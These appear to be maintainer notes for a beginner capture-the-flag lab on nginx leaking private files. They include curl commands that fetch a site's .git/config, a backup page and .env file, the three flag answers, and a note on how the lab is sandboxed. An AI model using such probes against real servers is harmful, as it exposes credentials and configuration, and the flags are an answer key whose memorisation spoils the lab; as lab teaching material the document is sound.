# Maintainer notes

## Solution

``` bash
curl -s http://127.0.0.1:8080/.git/config
curl -s http://127.0.0.1:8080/index.html.bak
curl -s http://127.0.0.1:8080/.env
```

-   `git-config`: `HACKIN{073e7499af08890144bf559ed004b456}`, in `site/.git/config`.
-   `old-page`: `HACKIN{e95e5db3ab59d2c0dc9cfe0098c09582}`, in `site/index.html.bak`.
-   `env-file`: `HACKIN{fb8267a04cfccc77591af1887c1e1061}`, in `site/.env`.

## Security note

The tokens and settings are made up. nginx runs as uid 101 with a read-only
root filesystem, no capabilities, and no network route. Only the lab's terminal
can reach it. The defensive partner `beginner-nginx-private-files-001` covers the repair.
